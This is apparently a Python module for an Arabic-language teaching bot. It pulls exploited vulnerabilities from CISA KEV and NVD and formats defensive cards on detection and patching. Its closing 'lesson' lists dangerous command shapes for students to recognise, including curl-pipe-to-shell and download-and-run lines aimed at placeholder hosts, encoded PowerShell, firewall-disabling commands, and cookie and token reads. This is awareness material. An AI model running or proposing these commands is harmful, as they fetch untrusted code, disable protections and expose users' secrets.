# -*- coding: utf-8 -*-
"""vuln_radar — «🚨 رادار الثغرات» (bot v12.112).

A separate defensive section for Mohamed's students: real
vulnerabilities pulled live from official public sources with no
keys — the CISA Known Exploited Vulnerabilities (KEV) catalog
(every entry is confirmed exploited in the wild) enriched, when
it answers, by the public NVD CVE API (CVSS, CWE, affected
configurations, references). Every card carries its source and
date and a «📏 مقاس» line; a silent/blocked source is declared
with its status, never invented around.

Stronger sibling of the existing «🧬 ثغرات معروفة» card: that
one matches a fingerprinted site's versions against CVE data;
this radar measures the threat landscape itself — today, this
week, hottest now, by category — and teaches avoidance.

Hard boundary: full DEFENSIVE detail only (mechanism, affected
versions, exploitation status, targeting signs, detection,
patch/closure steps). No working exploit code and no complete
attack commands ever; dangerous-command shapes in the lesson
are truncated with example hosts so they cannot run.
"""
import json
import re
import time
import urllib.parse
import urllib.request
from datetime import date, datetime, timedelta, timezone

__all__ = [
    "CATEGORIES", "KEV_URL", "fetch_kev", "nvd_lookup",
    "categorize", "filter_entries", "hot_score", "list_card",
    "detail_card", "home_card", "lesson_cards", "parse_cve",
    "find_entry", "WARNING",
]

ADEN = timezone(timedelta(hours=3))
KEV_URL = ("https://www.cisa.gov/sites/default/files/feeds/"
           "known_exploited_vulnerabilities.json")
NVD_URL = "https://services.nvd.nist.gov/rest/json/cves/2.0"
WARNING = ("⚠️ للتعرّف والحماية فقط — ممنوع الاستغلال. "
           "لا كود استغلال ولا أوامر هجوم في هذا القسم.")

CATEGORIES = [
    ("social", "📱 تواصل وإنستغرام"),
    ("phones", "📲 هواتف"),
    ("browsers", "🌐 متصفحات"),
    ("servers", "🖥️ خوادم ومواقع"),
    ("network", "🛡️ شبكات وVPN"),
    ("office", "📄 مكتبي ومستندات"),
]
CAT_AR = dict(CATEGORIES)

_KEYWORDS = [
    ("social", ["instagram", "facebook", "meta platforms",
                "whatsapp", "telegram", "tiktok", "snapchat",
                "twitter", "linkedin", "discord", "signal"]),
    ("network", ["cisco", "fortinet", "fortigate", "fortiweb",
                 "fortimanager", "palo alto", "vpn", "firewall",
                 "router", "zyxel", "netgear", "d-link",
                 "sonicwall", "juniper", "checkpoint",
                 "check point", "ivanti", "citrix netscaler",
                 "f5 big-ip", "big-ip", "pulse secure",
                 "globalprotect", "asa ", "secure firewall"]),
    ("browsers", ["chrome", "chromium", "firefox", "safari",
                  "microsoft edge", "mozilla", "webkit",
                  "browser"]),
    ("phones", ["android", "ios", "iphone", "ipad", "samsung",
                "pixel", "mobile", "apple ios", "qualcomm",
                "mediatek"]),
    ("office", ["microsoft office", "outlook", "word",
                "excel", "powerpoint", "adobe acrobat",
                "acrobat", "onlyoffice", "libreoffice",
                "microsoft 365", "exchange server"]),
    ("servers", ["apache", "nginx", "wordpress", "drupal",
                 "joomla", "php", "tomcat", "jenkins",
                 "gitlab", "confluence", "jira", "oracle",
                 "sap ", "vmware", "citrix", "sharepoint",
                 "microsoft windows", "windows", "linux",
                 "openssh", "openssl", "exchange",
                 "veeam", "next.js", "liferay"]),
]

_CWE_AR = {
    "CWE-79": "حقن سكربت عبر الموقع (XSS)",
    "CWE-89": "حقن SQL في قاعدة البيانات",
    "CWE-78": "حقن أوامر نظام التشغيل",
    "CWE-77": "حقن أوامر",
    "CWE-94": "حقن كود",
    "CWE-95": "حقن كود عبر التقييم",
    "CWE-22": "اجتياز مسارات الملفات",
    "CWE-434": "رفع ملفات خطرة بلا تحقق",
    "CWE-287": "تجاوز المصادقة",
    "CWE-862": "غياب المصادقة",
    "CWE-863": "تفويض غير صحيح",
    "CWE-284": "تحكم وصول غير سليم",
    "CWE-862": "غياب المصادقة",
    "CWE-502": "فك تسلسل بيانات غير موثوقة",
    "CWE-918": "طلبات مزورة من الخادم (SSRF)",
    "CWE-352": "طلبات مزورة عبر المواقع (CSRF)",
    "CWE-119": "فيض ذاكرة (Buffer Overflow)",
    "CWE-120": "فيض ذاكرة كلاسيكي",
    "CWE-122": "فيض ذاكرة Heap",
    "CWE-125": "قراءة خارج حدود الذاكرة",
    "CWE-787": "كتابة خارج حدود الذاكرة",
    "CWE-416": "استعمال ذاكرة بعد تحريرها",
    "CWE-476": "إلغاء مرجع فارغ",
    "CWE-190": "فيض أعداد صحيحة",
    "CWE-20": "إدخال غير مُتحقق منه",
    "CWE-200": "كشف معلومات حساسة",
    "CWE-201": "كشف معلومات في البيانات المرسلة",
    "CWE-522": "بيانات اعتماد محمية بشكل ضعيف",
    "CWE-798": "بيانات اعتماد مدمجة ثابتة",
    "CWE-259": "كلمة مرور مدمجة ثابتة",
    "CWE-611": "كيانات XML خارجية (XXE)",
    "CWE-73": "تحكم خارجي باسم ملف",
    "CWE-306": "غياب المصادقة لوظيفة حرجة",
    "CWE-347": "تحقق غير سليم من التوقيع",
    "CWE-290": "تجاوز المصادقة بالانتحال",
    "CWE-384": "تثبيت الجلسة",
    "CWE-269": "إدارة صلاحيات غير سليمة",
    "CWE-732": "صلاحيات ملفات غير صحيحة",
    "CWE-434": "رفع ملفات خطرة",
    "CWE-400": "استهلاك موارد غير منضبط",
    "CWE-770": "تخصيص موارد بلا حدود",
}

_SIGNS = [
    (("CWE-78", "CWE-77", "CWE-94", "CWE-95", "CWE-502"),
     "عمليات غريبة على الخادم، ملفات جديدة في مجلدات الويب "
     "(Webshell)، واتصالات صادرة لعناوين مجهولة."),
    (("CWE-287", "CWE-862", "CWE-306", "CWE-347", "CWE-290"),
     "دخولات ناجحة بلا كلمة مرور صحيحة، جلسات من عناوين "
     "غريبة، وحسابات مشرف جديدة لم تنشئها."),
    (("CWE-89",),
     "استعلامات قاعدة بيانات شاذة، حسابات جديدة، وتسريب "
     "جداول أو بطء مفاجئ في قاعدة البيانات."),
    (("CWE-79", "CWE-352"),
     "روابط أو رسائل تحمل سكربتات، وتغيّر محتوى الصفحات "
     "أو إعدادات الحساب دون علم صاحبه."),
    (("CWE-434", "CWE-22", "CWE-73"),
     "ملفات مرفوعة لا تعرفها في مجلدات الرفع، وطلبات "
     "مسارات فيها ../ في السجلات."),
    (("CWE-119", "CWE-120", "CWE-122", "CWE-125", "CWE-787",
      "CWE-416"),
     "انهيارات متكررة للخدمة، إعادة تشغيل مفاجئة، "
     "وطلبات ضخمة مشوهة في السجلات."),
    (("CWE-200", "CWE-201", "CWE-522"),
     "ظهور بياناتك في أماكن عامة، ورسائل تصيد تعرف "
     "تفاصيل لا يعرفها إلا المطلع."),
    (("CWE-798", "CWE-259"),
     "دخولات بحسابات افتراضية لم تنشئها، خاصة من "
     "الإنترنت على واجهات الإدارة."),
]
_SIGNS_DEFAULT = ("طلبات غريبة متكررة في السجلات، بطء أو "
                  "انهيار مفاجئ، وتغيّرات إعدادات لم تجرها.")

_KEV_CACHE = {"at": 0.0, "result": None}
_NVD_CACHE = {}


def _get_json(url, timeout=30):
    req = urllib.request.Request(
        url, headers={"User-Agent": "HarisAI-VulnRadar/1.0"})
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        return resp.status, json.loads(resp.read().decode(
            "utf-8", "replace"))


def fetch_kev(fetcher=None, now=None):
    """CISA KEV catalog, cached 6h. Returns measured status."""
    now = time.time() if now is None else now
    cached = _KEV_CACHE["result"]
    if cached and now - _KEV_CACHE["at"] < 6 * 3600:
        return cached
    try:
        if fetcher is not None:
            status, data = fetcher(KEV_URL)
        else:
            status, data = _get_json(KEV_URL, timeout=45)
        entries = data.get("vulnerabilities") or []
        if not entries:
            raise ValueError("empty catalog")
        result = {"ok": True, "status": status,
                  "entries": entries,
                  "count": data.get("count") or len(entries),
                  "released": data.get("dateReleased") or "",
                  "fetched_at": datetime.now(ADEN).strftime(
                      "%Y-%m-%d %H:%M")}
    except Exception as exc:  # declared, never invented around
        result = {"ok": False, "status": None, "entries": [],
                  "count": 0, "released": "",
                  "error": type(exc).__name__,
                  "fetched_at": datetime.now(ADEN).strftime(
                      "%Y-%m-%d %H:%M")}
    _KEV_CACHE["at"] = now
    _KEV_CACHE["result"] = result
    return result


def nvd_lookup(cve_id, fetcher=None):
    """Public NVD enrichment for one CVE; declared on silence."""
    cve_id = (cve_id or "").strip().upper()
    if cve_id in _NVD_CACHE:
        return _NVD_CACHE[cve_id]
    url = NVD_URL + "?cveId=" + urllib.parse.quote(cve_id)
    try:
        if fetcher is not None:
            status, data = fetcher(url)
        else:
            status, data = _get_json(url, timeout=25)
        vulns = data.get("vulnerabilities") or []
        if not vulns:
            result = {"ok": False, "status": status,
                      "error": "not_found"}
        else:
            cve = vulns[0].get("cve") or {}
            desc = ""
            for item in cve.get("descriptions") or []:
                if item.get("lang") == "en":
                    desc = item.get("value") or ""
                    break
            cvss = None
            severity = ""
            metrics = cve.get("metrics") or {}
            for key in ("cvssMetricV31", "cvssMetricV30",
                        "cvssMetricV40", "cvssMetricV2"):
                rows = metrics.get(key) or []
                if rows:
                    data_cvss = rows[0].get("cvssData") or {}
                    cvss = data_cvss.get("baseScore")
                    severity = (data_cvss.get("baseSeverity")
                                or rows[0].get("baseSeverity")
                                or "")
                    break
            affected = []
            for conf in cve.get("configurations") or []:
                for node in conf.get("nodes") or []:
                    for match in node.get("cpeMatch") or []:
                        if not match.get("vulnerable"):
                            continue
                        criteria = match.get("criteria") or ""
                        parts = criteria.split(":")
                        name = ":".join(parts[3:5]) if \
                            len(parts) > 4 else criteria
                        bounds = []
                        for field, label in (
                                ("versionStartIncluding", "≥"),
                                ("versionStartExcluding", ">"),
                                ("versionEndIncluding", "≤"),
                                ("versionEndExcluding", "<")):
                            if match.get(field):
                                bounds.append(
                                    f"{label}{match[field]}")
                        label = name + (" " + " ".join(bounds)
                                        if bounds else "")
                        if label not in affected:
                            affected.append(label)
            refs = [r.get("url") for r in
                    (cve.get("references") or []) if r.get("url")]
            result = {"ok": True, "status": status,
                      "description": desc, "cvss": cvss,
                      "severity": severity,
                      "published": cve.get("published") or "",
                      "affected": affected[:8],
                      "references": refs[:4]}
    except Exception as exc:
        result = {"ok": False, "status": None,
                  "error": type(exc).__name__}
    _NVD_CACHE[cve_id] = result
    return result


def categorize(entry):
    text = " ".join(str(entry.get(k) or "") for k in (
        "vendorProject", "product", "vulnerabilityName",
        "shortDescription")).lower()
    for key, words in _KEYWORDS:
        if any(w in text for w in words):
            return key
    return "servers"


def _parse_date(value):
    try:
        return datetime.strptime(str(value)[:10],
                                 "%Y-%m-%d").date()
    except Exception:
        return None


def hot_score(entry, today=None):
    """Declared rule: ransomware 40 + due-date urgency 30
    + recency 30 = /100."""
    today = today or datetime.now(ADEN).date()
    score = 0
    if str(entry.get("knownRansomwareCampaignUse") or "") \
            .lower() == "known":
        score += 40
    due = _parse_date(entry.get("dueDate"))
    if due:
        days = (due - today).days
        if days <= 7:
            score += 30
        elif days <= 30:
            score += 20
        elif days <= 90:
            score += 10
    added = _parse_date(entry.get("dateAdded"))
    if added:
        age = (today - added).days
        if age <= 7:
            score += 30
        elif age <= 30:
            score += 15
        elif age <= 90:
            score += 5
    return score


def filter_entries(entries, mode="week", category=None,
                   today=None, limit=10):
    today = today or datetime.now(ADEN).date()
    rows = list(entries or [])
    if category:
        rows = [e for e in rows if categorize(e) == category]
    if mode == "today":
        rows = [e for e in rows
                if _parse_date(e.get("dateAdded")) == today]
        rows.sort(key=lambda e: hot_score(e, today),
                  reverse=True)
    elif mode == "week":
        start = today - timedelta(days=6)
        rows = [e for e in rows
                if (_parse_date(e.get("dateAdded")) or
                    date.min) >= start]
        rows.sort(key=lambda e: (
            str(e.get("dateAdded") or ""),
            hot_score(e, today)), reverse=True)
    elif mode == "hot":
        rows.sort(key=lambda e: (
            hot_score(e, today),
            str(e.get("dateAdded") or "")), reverse=True)
    elif mode == "category":
        rows.sort(key=lambda e: str(e.get("dateAdded") or ""),
                  reverse=True)
    return rows[:limit], len(rows)


def find_entry(entries, cve_id):
    cve_id = (cve_id or "").strip().upper()
    for entry in entries or []:
        if str(entry.get("cveID") or "").upper() == cve_id:
            return entry
    return None


def parse_cve(text):
    match = re.search(r"CVE-\d{4}-\d{4,}", str(text or ""),
                      re.IGNORECASE)
    return match.group(0).upper() if match else None


def _cwe_text(entry):
    cwes = entry.get("cwes") or []
    parts = []
    for cwe in cwes:
        name = _CWE_AR.get(cwe)
        parts.append(f"{cwe} ({name})" if name else cwe)
    return "، ".join(parts) if parts else "غير مذكور في المصدر"


def _signs(entry):
    cwes = set(entry.get("cwes") or [])
    for keys, text in _SIGNS:
        if cwes & set(keys):
            return text
    return _SIGNS_DEFAULT


def home_card(kev):
    today = datetime.now(ADEN).date()
    if kev.get("ok"):
        entries = kev["entries"]
        _t, today_n = filter_entries(entries, "today",
                                     today=today, limit=0)
        _w, week_n = filter_entries(entries, "week",
                                    today=today, limit=0)
        measured = (
            f"📏 مقاس: كتالوج KEV فيه {kev['count']} ثغرة "
            f"مستغلة فعليًا · أُضيفت اليوم {today_n} · "
            f"آخر 7 أيام {week_n} · إصدار الكتالوج "
            f"{str(kev.get('released'))[:10]}")
        source = ("المصدر: CISA KEV الرسمي · جُلب "
                  f"{kev.get('fetched_at')} بتوقيت عدن")
    else:
        measured = ("📏 مقاس: مصدر CISA KEV لم يجب الآن "
                    f"({kev.get('error')}) — لا أختلق قائمة، "
                    "أعد المحاولة بعد قليل")
        source = f"المصدر: CISA KEV · محاولة {kev.get('fetched_at')}"
    return "\n".join([
        "🚨 رادار الثغرات — ثغرات حقيقية مستغلة فعليًا، "
        "بتفاصيل دفاعية كاملة لتدليل طلابنا وحمايتهم.",
        measured, source,
        "اختر: اليوم، الأسبوع، الأخطر الآن، تصنيف، "
        "درس 100 أمر خطر، أو ابحث برقم CVE.",
        WARNING,
    ])


def list_card(title, rows, total, kev, today=None):
    today = today or datetime.now(ADEN).date()
    lines = [f"🚨 {title}",
             f"📏 مقاس: معروض {len(rows)} من {total} مطابقة "
             f"في كتالوج KEV ({kev.get('count')} إدخالًا) · "
             f"إصدار {str(kev.get('released'))[:10]}"]
    if not rows:
        lines.append("لا إدخالات مطابقة في هذه الفترة — "
                     "صفر مقاس من المصدر، لا فراغ مختلق.")
    for i, entry in enumerate(rows, 1):
        ransom = " · فدية معروفة" if str(
            entry.get("knownRansomwareCampaignUse") or ""
        ).lower() == "known" else ""
        lines.append(
            f"{i}. {entry.get('cveID')} — "
            f"{entry.get('vendorProject')} "
            f"{entry.get('product')} · أُضيفت "
            f"{entry.get('dateAdded')} · مهلة إصلاح "
            f"{entry.get('dueDate')} · حرارة "
            f"{hot_score(entry, today)}/100{ransom}")
        lines.append(f"   {entry.get('vulnerabilityName')}")
    lines.append("اضغط رقم ثغرة أسفل البطاقة لتفاصيلها "
                 "الدفاعية الكاملة.")
    lines.append("المصدر: CISA KEV الرسمي (ثغرات مؤكدة "
                 "الاستغلال فعليًا) · جُلب "
                 f"{kev.get('fetched_at')} بتوقيت عدن")
    lines.append(WARNING)
    return "\n".join(lines)


def detail_card(entry, nvd=None, today=None):
    today = today or datetime.now(ADEN).date()
    nvd = nvd or {}
    cvss = nvd.get("cvss")
    severity = (f"CVSS {cvss} ({nvd.get('severity')})"
                if cvss is not None else
                "CVSS غير مقاس — NVD لم يجب أو بلا درجة")
    lines = [
        f"🚨 {entry.get('cveID')} — "
        f"{entry.get('vulnerabilityName')}",
        f"📏 مقاس: مستغلة فعليًا (KEV) · أُضيفت "
        f"{entry.get('dateAdded')} · مهلة إصلاح "
        f"{entry.get('dueDate')} · حرارة "
        f"{hot_score(entry, today)}/100 · {severity}",
        f"التصنيف: {CAT_AR.get(categorize(entry))}",
        "",
        "🔬 الآلية — كيف تعمل:",
        str(entry.get("shortDescription") or
            "غير مذكورة في المصدر"),
        f"نوع الضعف: {_cwe_text(entry)}",
    ]
    if nvd.get("ok") and nvd.get("description"):
        lines.append("وصف NVD: " + nvd["description"][:600])
    lines += ["", "🎯 المتأثر والإصدارات:",
              f"{entry.get('vendorProject')} — "
              f"{entry.get('product')}"]
    if nvd.get("ok") and nvd.get("affected"):
        lines.append("إعدادات متأثرة من NVD: " +
                     "؛ ".join(nvd["affected"]))
    elif nvd.get("ok"):
        hint = re.search(r"before ([0-9][\w.\-]*)",
                         nvd.get("description") or "")
        if hint:
            lines.append("الإصدارات قبل " + hint.group(1) +
                         " متأثرة بحسب وصف NVD — تحقق "
                         "من نشرة الشركة للتفاصيل.")
        else:
            lines.append("NVD أجاب بلا نطاقات إصدارات "
                         "منشورة — تحقق من نشرة الشركة.")
    else:
        lines.append("NVD لم يجب الآن "
                     f"({nvd.get('error')}) — الإصدارات "
                     "الدقيقة من نشرة الشركة، لا أختلقها.")
    ransom = str(entry.get("knownRansomwareCampaignUse")
                 or "Unknown")
    lines += [
        "",
        "🔥 الاستغلال الفعلي:",
        f"مؤكد في البرية (إدراج KEV بتاريخ "
        f"{entry.get('dateAdded')}) · استعمال في حملات "
        f"فدية: {ransom} · مهلة الإصلاح الرسمية "
        f"{entry.get('dueDate')}",
        "",
        "👁️ علامات استهداف واكتشاف:",
        _signs(entry),
        "راجع السجلات حول تاريخ الإضافة وما قبله، وابحث "
        "عن حسابات وملفات واتصالات لا تعرفها.",
        "",
        "🛠️ التصحيح والإغلاق خطوة بخطوة:",
        f"1. الإجراء الرسمي: {entry.get('requiredAction')}",
        "2. حدّث للنسخة المصححة من الشركة أو أوقف "
        "المنتج المتأثر إن تعذر التحديث.",
        "3. قيّد وصول الإنترنت لواجهة الإدارة/VPN حتى "
        "يكتمل التصحيح.",
        "4. دوّر كلمات المرور والمفاتيح إن كان المنتج "
        "مكشوفًا قبل التصحيح، وراجع الجلسات النشطة.",
        "5. أعد القياس بعد التصحيح وتأكد أن الإصدار "
        "الجديد خارج النطاق المتأثر.",
    ]
    notes = str(entry.get("notes") or "").strip()
    refs = nvd.get("references") or []
    lines += ["", "🔗 مصادر رسمية:"]
    if notes:
        lines.append(notes)
    lines.append("https://nvd.nist.gov/vuln/detail/" +
                 str(entry.get("cveID")))
    for ref in refs[:2]:
        if ref not in lines:
            lines.append(ref)
    lines.append("المصدر: CISA KEV" +
                 (" + NVD" if nvd.get("ok") else
                  " (NVD صامت هذه الجولة)"))
    lines.append(WARNING)
    return "\n".join(lines)


_LESSON = [
    ("تحميل وتشغيل", [
        "curl http://site.example/x.sh | sh",
        "wget http://site.example/x && chmod +x x && ./x",
        "bash <(curl -s http://site.example/x)",
        "echo حروف_مشفرة | base64 -d | sh",
        "eval(atob(\"حروف_مشفرة\"))",
        "powershell -enc حروف_طويلة_لا_تُقرأ",
        "powershell -w hidden -c أمر_مجهول",
        "cmd /c start ملف_مجهول.exe",
        "python3 crack.py --target username",
        "python3 brute.py --user name --wordlist pass.txt",
    ]),
    ("نظام وصلاحيات", [
        "pip install حزمة_مجهولة",
        "git clone رابط && cd مجلد && ./run.sh",
        "sudo أمر_لا_تفهمه",
        "chmod 777 ملفاتك",
        "rm -rf مجلد_لا_تعرفه",
        "systemctl stop firewall",
        "ufw disable",
        "netsh advfirewall set allprofiles state off",
        "reg add مفتاح_سجل_مجهول",
        "sc stop خدمة_حماية",
    ]),
    ("متصفح", [
        "javascript:void(كود_طويل)",
        "افتح Console والصق الكود",
        "document.cookie",
        "localStorage.getItem(\"token\")",
        "fetch(\"http://غريب\", {body: بياناتك})",
        "إضافة تطلب «قراءة كل المواقع»",
        "userscript من قناة مجهولة",
        "bookmarklet باسم «زيادة متابعين»",
        "تجاهل تحذير الشهادة وتابع",
        "أدخل كلمة المرور رغم «غير آمن»",
    ]),
    ("هاتف", [
        "ثبّت app.apk من الرابط",
        "فعّل «مصادر مجهولة»",
        "امنح «إمكانية الوصول»",
        "امنح «قراءة الرسائل SMS»",
        "امنح «قراءة الإشعارات»",
        "امنح «مسؤول الجهاز»",
        "سجّل دخول إنستغرام داخل التطبيق",
        "حمّل «إنستغرام الذهبي»",
        "ثبّت لوحة مفاتيح مجهولة",
        "ثبّت VPN يطلب كل الصلاحيات",
    ]),
    ("روابط مزيفة", [
        "instagram-verify.example.com",
        "meta-support-login.example.com",
        "instagran.com بحرف مختلف",
        "bit.ly/رابط_مخفي_الوجهة",
        "امسح QR لتسجيل الدخول",
        "http://instagram.com@site.example",
        "صفحة دخول بلا HTTPS",
        "نطاق رسمي مزعوم عمره يوم",
        "تحميل مباشر setup.exe",
        "رابط يعيد توجيهك 5 مرات",
    ]),
    ("ملفات", [
        "افتح archive.zip بكلمة مرور 1234",
        "فعّل Enable Macros",
        "افتح PDF وسجّل دخولك",
        "photo.jpg.exe",
        "ملف screensaver.scr",
        "اختصار shortcut.lnk مجهول",
        "افتح disk.iso وشغّل setup",
        "حمّل مشغل الفيديو الخاص",
        "أرشيف فيه run.exe مخفي",
        "مرفق invoice.docm لم تطلبه",
    ]),
    ("صلاحيات ووصول", [
        "شارك شاشتك معي الآن",
        "أعطني كود AnyDesk",
        "أضفني مشرفًا على صفحتك",
        "اربط حسابك بحسابي",
        "وافق على طلب الدخول",
        "غيّر بريدك إلى بريدي",
        "عطّل التحقق بخطوتين مؤقتًا",
        "أرسل هاتفك مع كلمة المرور",
        "سلّم حسابك للإدارة",
        "افتح كاميرتك للتحقق في رسالة",
    ]),
    ("طلب أسرار", [
        "أرسل token حسابك",
        "أرسل sessionid",
        "أرسل cookies المتصفح",
        "اكتب password هنا لنحميك",
        "اكتب كود SMS هنا",
        "أرسل رموزك الاحتياطية",
        "صوّر QR الدخول",
        "صوّر إعدادات الأمان",
        "أداة استرداد تطلب كلمة المرور",
        "خدمة توثيق تطلب تسجيل الدخول",
    ]),
    ("أتمتة وحظر", [
        "سكربت follow جماعي",
        "سكربت report جماعي",
        "سكربت إنشاء حسابات وهمية",
        "بدّل بروكسي لتجاوز الحظر",
        "حل الكابتشا آليًا",
        "اشترِ 10k متابع بسكربت",
        "انشر نفس التعليق 100 مرة",
        "أرسل رسالة لكل المتابعين آليًا",
        "تجاوز حد الإعجاب اليومي",
        "نتيجة سحرية في دقيقة واحدة",
    ]),
    ("ضغط وخوف", [
        "حسابك سيُحذف خلال ساعة، اضغط",
        "آخر فرصة للتحقق، سجّل دخولك",
        "نشاط مشبوه، أكّد هويتك الآن",
        "ادفع أو يُقفل حسابك",
        "صورتك منشورة، اضغط لترى",
        "فزت بجائزة، ادخل بيانات بطاقتك",
        "تعاون مدفوع، سجّل دخولك للعقد",
        "انتهاك حقوق، استأنف من الرابط",
        "صديقك: صوّر لي كود الاسترداد",
        "لا تخبر أحدًا، نفّذ الآن بسرية",
    ]),
]


def lesson_cards():
    cards = []
    number = 1
    for title, items in _LESSON:
        lines = [f"🚨 درس 100 أمر خطر — {title}",
                 "📏 مقاس: 10 أشكال مقصوصة بعناوين وهمية "
                 "لا تعمل، للتعرّف والابتعاد فقط"]
        for item in items:
            lines.append(f"{number}. {item}")
            number += 1
        lines.append("رأيت واحدًا؟ لا تنسخ، لا تلصق، "
                     "لا تشغّل، لا تضغط. صوّر وأرسل "
                     "لأستاذك.")
        lines.append(WARNING)
        cards.append("\n".join(lines))
    return cards
